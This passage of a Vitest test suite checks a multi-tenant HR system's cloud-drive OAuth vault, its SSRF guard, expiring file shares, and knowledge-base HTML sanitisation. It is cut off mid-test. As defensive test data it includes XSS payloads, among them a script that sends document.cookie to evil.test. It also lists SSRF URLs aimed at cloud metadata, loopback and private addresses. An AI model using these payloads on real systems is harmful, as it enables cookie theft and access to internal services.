import crypto from "crypto";
import http from "http";
import express from "express";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { CredentialVaultError, CredentialVaultService } from "../security/credential-vault.service";
import { SsrfGuardError, type DnsLookupFn } from "../security/ssrf-guard.service";

const mockState = vi.hoisted(() => ({
  settings: new Map<string, any>(),
}));

function settingCompositeKey(scope: string, scopeId: string | null | undefined, key: string) {
  return `${scope}::${scopeId ?? ""}::${key}`;
}

const mockPrisma = vi.hoisted(() => ({
  setting: {
    findFirst: vi.fn(async (args: any) => {
      const w = args?.where || {};
      const entry = mockState.settings.get(settingCompositeKey(w.scope || "TENANT", w.scopeId, w.key));
      if (!entry) return null;
      if (w.group && entry.group !== w.group) return null;
      return entry;
    }),
    findMany: vi.fn(async (args: any) => {
      const w = args?.where || {};
      const results: any[] = [];
      for (const entry of mockState.settings.values()) {
        if (w.scope && entry.scope !== w.scope) continue;
        if (w.scopeId && entry.scopeId !== w.scopeId) continue;
        if (w.group && entry.group !== w.group) continue;
        if (typeof w.key === "string" && entry.key !== w.key) continue;
        if (
          typeof w.key === "object" &&
          w.key !== null &&
          typeof w.key.startsWith === "string" &&
          !String(entry.key || "").startsWith(w.key.startsWith)
        ) {
          continue;
        }
        results.push(entry);
      }
      return results;
    }),
    create: vi.fn(async (args: any) => {
      const data = args?.data || {};
      const k = settingCompositeKey(data.scope || "TENANT", data.scopeId, data.key);
      const now = new Date();
      const record = {
        id: `set_${mockState.settings.size + 1}_${crypto.randomBytes(4).toString("hex")}`,
        version: 1,
        ...data,
        createdAt: now,
        updatedAt: now,
      };
      mockState.settings.set(k, record);
      return record;
    }),
    update: vi.fn(async (args: any) => {
      const targetId = args?.where?.id;
      for (const [k, entry] of mockState.settings.entries()) {
        if (entry.id === targetId) {
          const data = { ...(args?.data || {}) };
          let nextVersion = entry.version || 1;
          if (data.version && typeof data.version === "object" && data.version.increment) {
            nextVersion += Number(data.version.increment);
            delete data.version;
          }
          const updated = { ...entry, ...data, version: nextVersion, updatedAt: new Date() };
          mockState.settings.set(k, updated);
          return updated;
        }
      }
      throw new Error(`Setting '${targetId}' not found`);
    }),
    upsert: vi.fn(async (args: any) => {
      const uniq = args?.where?.scope_scopeId_key;
      const k = settingCompositeKey(uniq.scope, uniq.scopeId, uniq.key);
      const existing = mockState.settings.get(k);
      const now = new Date();
      const record = existing
        ? { ...existing, ...args.update, version: (existing.version || 1) + 1, updatedAt: now }
        : {
            id: `set_${mockState.settings.size + 1}_${crypto.randomBytes(4).toString("hex")}`,
            version: 1,
            ...args.create,
            createdAt: now,
            updatedAt: now,
          };
      mockState.settings.set(k, record);
      return record;
    }),
  },
}));

vi.mock("../../prisma", () => ({
  prisma: mockPrisma,
  rawPrisma: mockPrisma,
}));

vi.mock("../../middleware/auth", () => ({
  requireAuth: (req: any, res: any, next: any) => {
    if (!req.user) return res.status(401).json({ error: "Unauthorized" });
    return next();
  },
}));

vi.mock("../../middleware/tenant-context.middleware", () => ({
  resolveTenantContext: (_req: any, _res: any, next: any) => next(),
}));

vi.mock("../../middleware/entitlements", () => ({
  requireCoreModule: () => (_req: any, _res: any, next: any) => next(),
}));

import {
  CLOUD_STORAGE_PROVIDER_KEYS,
  CLOUD_STORAGE_PROVIDERS,
  CloudDriveVaultError,
  CloudDriveVaultService,
  InMemoryCloudDriveKbStore,
  KbRevisionService,
} from "../cloud-drive-vault.service";
import { tenantStorageRouter } from "../../routes/tenant-storage.routes";
import { knowledgeBaseRouter } from "../../routes/knowledge-base.routes";

const deterministicDnsLookup: DnsLookupFn = async (hostname) => {
  if (hostname === "rebind-imds.evil.test") {
    return [{ address: "169.254.169.254", family: 4 }];
  }
  if (hostname === "rebind-loopback.evil.test") {
    return [{ address: "127.0.0.1", family: 4 }];
  }
  if (hostname === "rebind-private.evil.test") {
    return [{ address: "10.20.30.40", family: 4 }];
  }
  return [{ address: "93.184.216.34", family: 4 }];
};

async function invokeApp(
  app: express.Express,
  method: string,
  path: string,
  body?: Record<string, unknown>,
  extraHeaders?: Record<string, string>
): Promise<{ status: number; json: any; text: string }> {
  return new Promise((resolve, reject) => {
    const server = app.listen(0, "127.0.0.1", () => {
      const addr = server.address();
      if (!addr || typeof addr === "string") {
        server.close();
        reject(new Error("Failed to bind ephemeral port"));
        return;
      }
      const payload = body !== undefined ? JSON.stringify(body) : undefined;
      const headers: Record<string, string | number> = { ...(extraHeaders || {}) };
      if (payload !== undefined) {
        headers["content-type"] = "application/json";
        headers["content-length"] = Buffer.byteLength(payload);
      }
      const req = http.request(
        {
          hostname: "127.0.0.1",
          port: addr.port,
          path,
          method,
          headers,
        },
        (res) => {
          const chunks: Buffer[] = [];
          res.on("data", (c) => chunks.push(c));
          res.on("end", () => {
            const text = Buffer.concat(chunks).toString("utf8");
            let json: any = null;
            try {
              json = text ? JSON.parse(text) : null;
            } catch {
              json = null;
            }
            server.close(() => resolve({ status: res.statusCode || 0, json, text }));
          });
        }
      );
      req.on("error", (err) => server.close(() => reject(err)));
      if (payload !== undefined) req.write(payload);
      req.end();
    });
  });
}

describe("CloudDriveVaultService, KbRevisionService & HTTP Routes", () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mockState.settings.clear();
    CloudDriveVaultService.resetStore();
    CloudDriveVaultService.resetDnsLookup();
  });

  afterEach(() => {
    CloudDriveVaultService.resetStore();
    CloudDriveVaultService.resetDnsLookup();
  });

  // ─── 1. Cloud Drive OAuth Vault (Unit Tests) ───────────────────────────────

  describe("4-Provider Cloud Drive OAuth Vault", () => {
    it("exports all 4 exact cloud storage providers with OAuth endpoints, scopes, and required fields", () => {
      expect(CLOUD_STORAGE_PROVIDER_KEYS).toEqual(["google_drive", "onedrive", "dropbox", "box"]);
      expect(CLOUD_STORAGE_PROVIDERS.map((p) => p.providerKey)).toEqual([
        "google_drive",
        "onedrive",
        "dropbox",
        "box",
      ]);

      for (const provider of CLOUD_STORAGE_PROVIDERS) {
        expect(provider.authorizationUrl.startsWith("https://")).toBe(true);
        expect(provider.tokenEndpoint.startsWith("https://")).toBe(true);
        expect(provider.defaultScopes.length).toBeGreaterThan(0);
        expect(provider.requiredConfigFields).toEqual(["clientId", "clientSecret"]);
      }
    });

    it("encrypts OAuth secrets via Vault AES-256-GCM bound to tenant+provider AAD, masks reads, and isolates tenants", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      const rawClientSecret = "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Key9876";
      const rawAccessToken = "ya29.a0AfB_byC_secretGoogleDriveAccessToken1234";
      const rawRefreshToken = "1//0gRefreshTokenGoogleDriveVaultSecret5678";

      const saved = await CloudDriveVaultService.saveCloudDriveConfig(
        "tenant-alpha",
        "google_drive",
        {
          clientId: "1234567890.apps.googleusercontent.com",
          clientSecret: rawClientSecret,
          accessToken: rawAccessToken,
          refreshToken: rawRefreshToken,
          accountEmail: "ops@alpha-corp.example",
          customEndpointUrl: "https://drive-proxy.alpha-corp.example/v3",
          rootFolderPath: "/HRMS-Vault",
          enabled: true,
        },
        "user-admin-1",
        { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
      );

      // Masked response must NEVER expose raw plaintext secrets
      expect(saved.providerKey).toBe("google_drive");
      expect(saved.configured).toBe(true);
      expect(saved.connected).toBe(true);
      expect(saved.accountEmail).toBe("ops@alpha-corp.example");
      expect(saved.hasClientSecret).toBe(true);
      expect(saved.hasAccessToken).toBe(true);
      expect(saved.hasRefreshToken).toBe(true);
      expect(saved.maskedClientSecret).toContain("9876");
      expect(saved.maskedClientSecret).not.toContain("superSecretGoogleDrive");
      expect(saved.maskedAccessToken).toContain("1234");
      expect(saved.maskedRefreshToken).toContain("5678");
      const savedJson = JSON.stringify(saved);
      expect(savedJson).not.toContain(rawClientSecret);
      expect(savedJson).not.toContain(rawAccessToken);
      expect(savedJson).not.toContain(rawRefreshToken);

      // Raw store snapshot must contain ZERO plaintext secrets — only v1 AES-256-GCM envelope
      const rawStoreDump = JSON.stringify(store.getRawSnapshot());
      expect(rawStoreDump).not.toContain(rawClientSecret);
      expect(rawStoreDump).not.toContain(rawAccessToken);
      expect(rawStoreDump).not.toContain(rawRefreshToken);

      const stored = await CloudDriveVaultService.getStoredCloudDriveRecord(
        "tenant-alpha",
        "google_drive"
      );
      expect(stored?.encryptedSecrets).toBeTruthy();
      expect(CredentialVaultService.isEncryptedEnvelope(stored?.encryptedSecrets)).toBe(true);

      // Verify decryption succeeds strictly with `${tenantId}:cloud_drive:${providerKey}` AAD
      const decrypted = CredentialVaultService.decryptJson<{
        clientSecret: string;
        accessToken: string;
        refreshToken: string;
      }>("tenant-alpha", "cloud_drive:google_drive", stored!.encryptedSecrets!);
      expect(decrypted.clientSecret).toBe(rawClientSecret);
      expect(decrypted.accessToken).toBe(rawAccessToken);
      expect(decrypted.refreshToken).toBe(rawRefreshToken);

      // Cross-tenant and cross-provider AAD replay MUST fail closed
      expect(() =>
        CredentialVaultService.decryptJson(
          "tenant-beta",
          "cloud_drive:google_drive",
          stored!.encryptedSecrets!
        )
      ).toThrowError(CredentialVaultError);

      expect(() =>
        CredentialVaultService.decryptJson(
          "tenant-alpha",
          "cloud_drive:onedrive",
          stored!.encryptedSecrets!
        )
      ).toThrowError(CredentialVaultError);

      // listCloudDrives returns all 4 providers for tenant-alpha and zero leakage for tenant-beta
      const alphaList = await CloudDriveVaultService.listCloudDrives("tenant-alpha");
      expect(alphaList).toHaveLength(4);
      expect(alphaList.find((p) => p.providerKey === "google_drive")?.connected).toBe(true);
      expect(alphaList.find((p) => p.providerKey === "dropbox")?.configured).toBe(false);

      const betaList = await CloudDriveVaultService.listCloudDrives("tenant-beta");
      expect(betaList.every((p) => !p.configured && !p.connected && !p.hasClientSecret)).toBe(true);
    });

    it("generates RFC 7636 PKCE S256 authorization URLs and signed anti-CSRF state for all 4 providers", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      for (const providerKey of CLOUD_STORAGE_PROVIDER_KEYS) {
        await CloudDriveVaultService.saveCloudDriveConfig(
          "tenant-pkce",
          providerKey,
          {
            clientId: `client-${providerKey}-id`,
            clientSecret: `secret-${providerKey}-value-9999`,
            enabled: true,
          },
          "admin-1",
          { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
        );

        const started = await CloudDriveVaultService.generateOAuthPkceStart(
          "tenant-pkce",
          providerKey,
          "https://app.masterhrms.example/oauth/callback",
          { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
        );

        expect(started.providerKey).toBe(providerKey);
        expect(started.codeChallengeMethod).toBe("S256");
        expect(started.codeChallenge).toMatch(/^[A-Za-z0-9_-]{43}$/);
        expect((started as any).codeVerifier).toBeUndefined();

        const parsedUrl = new URL(started.authorizeUrl);
        expect(parsedUrl.searchParams.get("response_type")).toBe("code");
        expect(parsedUrl.searchParams.get("client_id")).toBe(`client-${providerKey}-id`);
        expect(parsedUrl.searchParams.get("redirect_uri")).toBe(
          "https://app.masterhrms.example/oauth/callback"
        );
        expect(parsedUrl.searchParams.get("code_challenge")).toBe(started.codeChallenge);
        expect(parsedUrl.searchParams.get("code_challenge_method")).toBe("S256");
        expect(parsedUrl.searchParams.get("state")).toBe(started.state);

        // Verify signed anti-CSRF state verification
        expect(CloudDriveVaultService.verifyOAuthState("tenant-pkce", providerKey, started.state).valid).toBe(true);
        expect(CloudDriveVaultService.verifyOAuthState("tenant-other", providerKey, started.state).valid).toBe(false);
        expect(
          CloudDriveVaultService.verifyOAuthState(
            "tenant-pkce",
            providerKey === "box" ? "dropbox" : "box",
            started.state
          ).valid
        ).toBe(false);
        expect(
          CloudDriveVaultService.verifyOAuthState("tenant-pkce", providerKey, `${started.state}tampered`).valid
        ).toBe(false);
      }

      // Verify stored PKCE verifier is encrypted in Vault and mathematically matches S256 challenge
      const sessions = await store.loadPkceSessions("tenant-pkce");
      expect(sessions).toHaveLength(4);
      for (const session of sessions) {
        expect(CredentialVaultService.isEncryptedEnvelope(session.encryptedCodeVerifier)).toBe(true);
        const decryptedVerifier = CredentialVaultService.decryptString(
          "tenant-pkce",
          `cloud_drive_pkce:${session.providerKey}`,
          session.encryptedCodeVerifier
        );
        const recomputedChallenge = crypto
          .createHash("sha256")
          .update(decryptedVerifier, "ascii")
          .digest("base64url");
        expect(recomputedChallenge).toBe(session.codeChallenge);
      }
    });

    it("blocks SSRF private/IMDS/loopback/DNS-rebinding URLs on custom endpoints, OAuth redirectUri, and indexed file links", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      const ssrfUrls = [
        "http://169.254.169.254/latest/meta-data/",
        "https://169.254.169.254/latest/meta-data/",
        "https://127.0.0.1:8080/internal",
        "https://localhost/admin",
        "https://10.0.0.15/drive",
        "https://192.168.1.50/files",
        "https://rebind-imds.evil.test/api",
        "https://rebind-loopback.evil.test/api",
        "https://rebind-private.evil.test/api",
      ];

      for (const badUrl of ssrfUrls) {
        await expect(
          CloudDriveVaultService.saveCloudDriveConfig(
            "tenant-ssrf",
            "onedrive",
            { clientId: "cid-1", customEndpointUrl: badUrl, enabled: true },
            "admin",
            { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
          )
        ).rejects.toThrowError(SsrfGuardError);

        await expect(
          CloudDriveVaultService.indexCloudFileLink(
            "tenant-ssrf",
            "box",
            { externalFileId: "ext-1", name: "evil.pdf", webUrl: badUrl },
            { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
          )
        ).rejects.toThrowError(SsrfGuardError);
      }

      // Also block SSRF on OAuth redirectUri
      await CloudDriveVaultService.saveCloudDriveConfig(
        "tenant-ssrf",
        "dropbox",
        { clientId: "dbx-1", clientSecret: "dbx-secret-value-1234", enabled: true },
        "admin",
        { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
      );
      await expect(
        CloudDriveVaultService.generateOAuthPkceStart(
          "tenant-ssrf",
          "dropbox",
          "https://127.0.0.1/callback",
          { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
        )
      ).rejects.toThrowError(SsrfGuardError);
    });

    it("indexes cloud file links across providers with unified search and live syncedFileCount", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      await CloudDriveVaultService.indexCloudFileLink(
        "tenant-files",
        "google_drive",
        {
          externalFileId: "gd-101",
          name: "Q4 Payroll Audit.pdf",
          mimeType: "application/pdf",
          sizeBytes: 245760,
          webUrl: "https://drive.google.com/file/d/gd-101/view",
          folderPath: "/Finance/2026",
        },
        { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
      );

      await CloudDriveVaultService.indexCloudFileLink(
        "tenant-files",
        "box",
        {
          externalFileId: "box-202",
          name: "Employee Handbook.docx",
          mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
          sizeBytes: 88120,
          webUrl: "https://app.box.com/file/202",
          folderPath: "/HR/Policies",
        },
        { ssrfOptions: { dnsLookup: deterministicDnsLookup } }
      );

      const allFiles = await CloudDriveVaultService.listIndexedFiles("tenant-files");
      expect(allFiles).toHaveLength(2);

      const boxOnly = await CloudDriveVaultService.listIndexedFiles("tenant-files", "box");
      expect(boxOnly).toHaveLength(1);
      expect(boxOnly[0].externalFileId).toBe("box-202");

      const searchMatch = await CloudDriveVaultService.listIndexedFiles("tenant-files", undefined, {
        search: "payroll",
      });
      expect(searchMatch).toHaveLength(1);
      expect(searchMatch[0].providerKey).toBe("google_drive");

      const drives = await CloudDriveVaultService.listCloudDrives("tenant-files");
      expect(drives.find((d) => d.providerKey === "google_drive")?.syncedFileCount).toBe(1);
      expect(drives.find((d) => d.providerKey === "box")?.syncedFileCount).toBe(1);
      expect(drives.find((d) => d.providerKey === "onedrive")?.syncedFileCount).toBe(0);
    });
  });

  // ─── 2. Expiring Password-Protected Public File Shares (Unit Tests) ────────

  describe("Expiring Password-Protected Public File Shares", () => {
    it("stores tokens ONLY as SHA-256 hashes and passwords ONLY as salted scrypt hashes, enforcing 401/410 lifecycle", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      const secretPass = "UltraSecure!SharePass2026";
      const created = await CloudDriveVaultService.createSecureShare("tenant-share-a", {
        fileName: "Compensation-Bands-2026.pdf",
        fileId: "internal/tenant-share-a/secret-folder/file-77.pdf",
        storageProvider: "r2",
        mimeType: "application/pdf",
        sizeBytes: 512000,
        password: secretPass,
        maxDownloads: 2,
        expiresInHours: 12,
        createdBy: "hr-director-1",
      });

      expect(created.token.length).toBeGreaterThanOrEqual(40);
      expect(created.share.requiresPassword).toBe(true);
      expect(created.share.maxDownloads).toBe(2);
      expect(created.share.remainingDownloads).toBe(2);
      expect(created.share.status).toBe("active");

      // Raw store snapshot MUST NOT contain raw token or plaintext password
      const rawSnapshot = JSON.stringify(store.getRawSnapshot());
      expect(rawSnapshot).not.toContain(created.token);
      expect(rawSnapshot).not.toContain(secretPass);

      const expectedTokenHash = crypto.createHash("sha256").update(created.token).digest("hex");
      expect(rawSnapshot).toContain(expectedTokenHash);

      const storedShares = await store.loadShares("tenant-share-a");
      expect(storedShares[0].tokenHash).toBe(expectedTokenHash);
      expect(storedShares[0].passwordHash).toMatch(/^[0-9a-f]{32}:[0-9a-f]{64}$/);

      // Inspect returns strictly non-sensitive metadata (no internal paths, no tenantId, no hashes)
      const meta = await CloudDriveVaultService.inspectPublicShare(created.token);
      expect(meta).toEqual({
        fileName: "Compensation-Bands-2026.pdf",
        mimeType: "application/pdf",
        sizeBytes: 512000,
        requiresPassword: true,
        remainingDownloads: 2,
        expiresAt: created.share.expiresAt,
      });
      const metaDump = JSON.stringify(meta);
      expect(metaDump).not.toContain("tenant-share-a");
      expect(metaDump).not.toContain("secret-folder");
      expect(metaDump).not.toContain(expectedTokenHash);

      // Wrong password -> HTTP 401 INVALID_SHARE_PASSWORD (does NOT consume download count)
      await expect(
        CloudDriveVaultService.accessPublicShare(created.token, { password: "WrongPassword" })
      ).rejects.toMatchObject({ statusCode: 401, code: "INVALID_SHARE_PASSWORD" });

      await expect(
        CloudDriveVaultService.accessPublicShare(created.token, {})
      ).rejects.toMatchObject({ statusCode: 401, code: "INVALID_SHARE_PASSWORD" });

      // Valid download #1 -> 200, remainingDownloads: 1
      const dl1 = await CloudDriveVaultService.accessPublicShare(created.token, {
        password: secretPass,
        ipAddress: "203.0.113.10",
      });
      expect(dl1.authorized).toBe(true);
      expect(dl1.downloadNumber).toBe(1);
      expect(dl1.remainingDownloads).toBe(1);

      // Valid download #2 -> 200, remainingDownloads: 0
      const dl2 = await CloudDriveVaultService.accessPublicShare(created.token, {
        password: secretPass,
        ipAddress: "203.0.113.11",
      });
      expect(dl2.downloadNumber).toBe(2);
      expect(dl2.remainingDownloads).toBe(0);

      // Download #3 -> HTTP 410 SHARE_DOWNLOAD_LIMIT_REACHED
      await expect(
        CloudDriveVaultService.accessPublicShare(created.token, { password: secretPass })
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_DOWNLOAD_LIMIT_REACHED" });

      await expect(
        CloudDriveVaultService.inspectPublicShare(created.token)
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_DOWNLOAD_LIMIT_REACHED" });

      // Cross-tenant isolation: tenant-share-b cannot list or revoke tenant-share-a's share
      expect(await CloudDriveVaultService.listShares("tenant-share-b")).toEqual([]);
      await expect(
        CloudDriveVaultService.revokeShare("tenant-share-b", created.share.id, "attacker")
      ).rejects.toMatchObject({ statusCode: 404, code: "SHARE_NOT_FOUND" });

      // listShares never exposes raw token, tokenHash, or passwordHash
      const listed = await CloudDriveVaultService.listShares("tenant-share-a");
      expect(listed).toHaveLength(1);
      expect(listed[0].status).toBe("exhausted");
      expect(JSON.stringify(listed)).not.toContain(created.token);
      expect(JSON.stringify(listed)).not.toContain(expectedTokenHash);
      expect(JSON.stringify(listed)).not.toContain(storedShares[0].passwordHash!);
    });

    it("enforces expiration (HTTP 410 SHARE_EXPIRED) and instant revocation (HTTP 410 SHARE_REVOKED)", async () => {
      const store = new InMemoryCloudDriveKbStore();
      CloudDriveVaultService.setStore(store);

      const expShare = await CloudDriveVaultService.createSecureShare("tenant-life", {
        fileName: "Board-Deck.pdf",
        expiresInHours: 1,
      });

      // Still valid now
      const activeMeta = await CloudDriveVaultService.inspectPublicShare(expShare.token);
      expect(activeMeta.fileName).toBe("Board-Deck.pdf");

      // Expired 2 hours later -> HTTP 410 SHARE_EXPIRED
      const twoHoursLater = new Date(Date.now() + 2 * 3600 * 1000);
      await expect(
        CloudDriveVaultService.inspectPublicShare(expShare.token, { now: twoHoursLater })
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_EXPIRED" });

      await expect(
        CloudDriveVaultService.accessPublicShare(expShare.token, { now: twoHoursLater })
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_EXPIRED" });

      // Instant revocation -> HTTP 410 SHARE_REVOKED
      const revShare = await CloudDriveVaultService.createSecureShare("tenant-life", {
        fileName: "Revocable-Report.xlsx",
        expiresInHours: 48,
      });
      const revoked = await CloudDriveVaultService.revokeShare(
        "tenant-life",
        revShare.share.id,
        "security-admin"
      );
      expect(revoked.status).toBe("revoked");
      expect(revoked.revokedBy).toBe("security-admin");

      await expect(
        CloudDriveVaultService.inspectPublicShare(revShare.token)
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_REVOKED" });
      await expect(
        CloudDriveVaultService.accessPublicShare(revShare.token)
      ).rejects.toMatchObject({ statusCode: 410, code: "SHARE_REVOKED" });
    });
  });

  // ─── 3. Knowledge Base XSS Sanitization, Revisions, Rollback & Voting ──────

  describe("KbRevisionService (XSS Sanitization, Revisions, Rollback & Voting)", () => {
    it("strips XSS payloads while preserving safe HTML structure", () => {
      const malicious = [
        "<h2>VPN Setup Guide</h2>",
        '<p onclick="stealCookies()">Follow these steps:</p>',
        '<script>fetch("https://evil.test?c=" + document.cookie)</script>',
        '<ul><li>Install client</li><li>Run <code>vpn connect</code></li></ul>',
        '<img src="x" onerror="alert(1)" />',
        '<a href="javascript:alert(1)">Bad Link</a>',
        '<a href="https://docs.masterhrms.example/vpn" target="_blank">Official Docs</a>',
        '<svg onload="alert(1)"><circle r="10"/></svg>',
        '<iframe src="https://evil.example/embed"></iframe>',
      ].join("");

      const clean = KbRevisionService.sanitizeArticleContent(malicious);

      expect(clean).toContain("<h2>VPN Setup Guide</h2>");
      expect(clean).toContain("<p>Follow these steps:</p>");
      expect(clean).toContain("<ul><li>Install client</li><li>Run <code>vpn connect</code></li></ul>");
      expect(clean).toContain(
        '<a href="https://docs.masterhrms.example/vpn" target="_blank" rel="noopener noreferrer">Official Docs</a>'
      );

      expect(clean.toLowerCase()).not.toContain("<script");
      expect(clean.toLowerCase()).not.toContain("onerror");
      expect(clean.toLowerCase()).not.toContain("onclick");
      expect(clean.toLowerCase()).not.toContain("onload");
      expect(clean.toLowerCase()).not.toContain("javascript:");
      expect(clean.toLowerCase()).not.toContain("<svg");
      expect(clean.toLowerCase()).not.toContain("<iframe");
    });

    it("records incremental revisions with SHA-256 hashes, supports append-only rollback, and tracks deduplicated helpfulness votes", async () => {
      const store = new InMemoryCloudDriveKbStore();
      KbRevisionService.setStore(store);

      const v1 = await KbRevisionService.recordRevision("tenant-kb", "art-1", {
        title: "Leave Policy",
        summary: "Annual leave rules",
        content: "<h2>Annual Leave</h2><p>20 days per year.</p>",
        editedBy: "alice",
      });
      const v2 = await KbRevisionService.recordRevision("tenant-kb", "art-1", {
        title: "Leave Policy (Updated)",
        summary: "Updated leave rules",
        content: "<h2>Annual Leave</h2><p>25 days per year.</p><script>alert(1)</script>",
        editedBy: "bob",
      });

      expect(v1.version).toBe(1);
      expect(v1.versionLabel).toBe("v1");
      expect(v1.contentHash).toMatch(/^[0-9a-f]{64}$/);
      expect(v2.version).toBe(2);
      expect(v2.versionLabel).toBe("v2");
      expect(v2.content).not.toContain("<script");
      expect(v2.contentHash).not.toBe(v1.contentHash);

      // Roll back to v1 -> records v3 restoring v1 content cleanly
      const rollback = await KbRevisionService.getRevisionForRollback(
        "tenant-kb",
        "art-1",
        v1.id,
        { editedBy: "carol" }
      );
      expect(rollback.revision.version).toBe(3);
      expect(rollback.revision.versionLabel).toBe("v3");
      expect(rollback.revision.restoredFromRevisionId).toBe(v1.id);
      expect(rollback.title).toBe("Leave Policy");
      expect(rollback.content).toBe("<h2>Annual Leave</h2><p>20 days per year.</p>");
      expect(rollback.revision.contentHash).toBe(v1.contentHash);

      const history = await KbRevisionService.listRevisions("tenant-kb", "art-1");
      expect(history.map((r) => r.versionLabel)).toEqual(["v3", "v2", "v1"]);

      // Cross-tenant isolation on revisions
      expect(await KbRevisionService.listRevisions("tenant-other", "art-1")).toEqual([]);
      await expect(
        KbRevisionService.getRevisionForRollback("tenant-other", "art-1", v1.id)
      ).rejects.toMatchObject({ statusCode: 404, code: "REVISION_NOT_FOUND" });

      // Helpfulness voting with per-voter deduplication and vote switching
      const vote1 = await KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
        voterKey: "emp-1",
        helpful: true,
      });
      expect(vote1).toMatchObject({ helpfulCount: 1, unhelpfulCount: 0, totalVotes: 1, helpfulRatio: 1 });

      const vote2 = await KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
        voterKey: "emp-2",
        helpful: false,
      });
      expect(vote2).toMatchObject({ helpfulCount: 1, unhelpfulCount: 1, totalVotes: 2, helpfulRatio: 0.5 });

      // Duplicate vote by emp-1 does not double count
      const voteDup = await KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
        voterKey: "emp-1",
        helpful: true,
      });
      expect(voteDup).toMatchObject({ helpfulCount: 1, unhelpfulCount: 1, totalVotes: 2, helpfulRatio: 0.5 });

      // emp-2 switches vote to helpful
      const voteSwitch = await KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
        voterKey: "emp-2",
        helpful: true,
      });
      expect(voteSwitch).toMatchObject({ helpfulCount: 2, unhelpfulCount: 0, totalVotes: 2, helpfulRatio: 1 });
    });
  });

  // ─── 4. Express HTTP Integration Tests ─────────────────────────────────────

  describe("Express HTTP Integration — tenant-storage.routes.ts & knowledge-base.routes.ts", () => {
    function buildStorageApp(userResolver: () => any) {
      const app = express();
      app.use(express.json());
      app.use((req: any, _res, next) => {
        const u = userResolver();
        if (u) req.user = u;
        next();
      });
      app.use("/api/v1/tenant/storage", tenantStorageRouter);
      return app;
    }

    function buildKbApp(userResolver: () => any) {
      const app = express();
      app.use(express.json());
      app.use((req: any, _res, next) => {
        const u = userResolver();
        if (u) req.user = u;
        next();
      });
      app.use("/api/knowledge-base", knowledgeBaseRouter);
      return app;
    }

    it("enforces JWT & admin auth on /cloud-drives and /shares while allowing unauthenticated /public/shares/:token* with 401/200/410", async () => {
      CloudDriveVaultService.setDnsLookup(deterministicDnsLookup);

      let currentUser: any = null;
      const app = buildStorageApp(() => currentUser);

      // 1. Unauthenticated requests to protected cloud-drives & shares routes -> 401
      expect((await invokeApp(app, "GET", "/api/v1/tenant/storage/cloud-drives")).status).toBe(401);
      expect(
        (await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/google_drive", { clientId: "x" })).status
      ).toBe(401);
      expect((await invokeApp(app, "GET", "/api/v1/tenant/storage/shares")).status).toBe(401);
      expect(
        (await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", { fileName: "a.pdf" })).status
      ).toBe(401);
      // Existing storage route remains protected
      expect((await invokeApp(app, "GET", "/api/v1/tenant/storage/summary")).status).toBe(401);

      // 2. Non-admin employee receives 403
      currentUser = { userId: "emp-1", tenantId: "tenant-http-1", roles: ["employee"] };
      expect((await invokeApp(app, "GET", "/api/v1/tenant/storage/cloud-drives")).status).toBe(403);
      expect((await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", { fileName: "a.pdf" })).status).toBe(403);

      // 3. Tenant admin configures cloud drive, initiates PKCE, indexes file, and gets SSRF blocked (400)
      currentUser = { userId: "admin-1", tenantId: "tenant-http-1", roles: ["tenant_admin"] };

      const ssrfSave = await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/onedrive", {
        clientId: "od-client",
        customEndpointUrl: "http://169.254.169.254/latest/meta-data/",
        enabled: true,
      });
      expect(ssrfSave.status).toBe(400);
      expect(ssrfSave.json.success).toBe(false);

      const okSave = await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/google_drive", {
        clientId: "gd-client-id",
        clientSecret: "gd-client-secret-topsecret-4444",
        accessToken: "gd-access-token-secret-5555",
        accountEmail: "storage@http-tenant.example",
        enabled: true,
      });
      expect(okSave.status).toBe(200);
      expect(okSave.json.provider.connected).toBe(true);
      expect(okSave.json.provider.maskedClientSecret).toContain("4444");
      expect(okSave.text).not.toContain("topsecret");

      const pkceRes = await invokeApp(
        app,
        "POST",
        "/api/v1/tenant/storage/cloud-drives/google_drive/oauth-start",
        { redirectUri: "https://erp.http-tenant.example/oauth/google-drive/callback" }
      );
      expect(pkceRes.status).toBe(200);
      expect(pkceRes.json.codeChallengeMethod).toBe("S256");
      expect(pkceRes.json.authorizeUrl).toContain("accounts.google.com");

      const ssrfFile = await invokeApp(
        app,
        "POST",
        "/api/v1/tenant/storage/cloud-drives/google_drive/files",
        {
          externalFileId: "bad-1",
          name: "imds.txt",
          webUrl: "https://rebind-imds.evil.test/steal",
        }
      );
      expect(ssrfFile.status).toBe(400);
      expect(ssrfFile.json.code).toBe("PRIVATE_IP_BLOCKED");

      const okFile = await invokeApp(
        app,
        "POST",
        "/api/v1/tenant/storage/cloud-drives/google_drive/files",
        {
          externalFileId: "file-900",
          name: "Offer-Letter-Template.docx",
          mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
          sizeBytes: 34200,
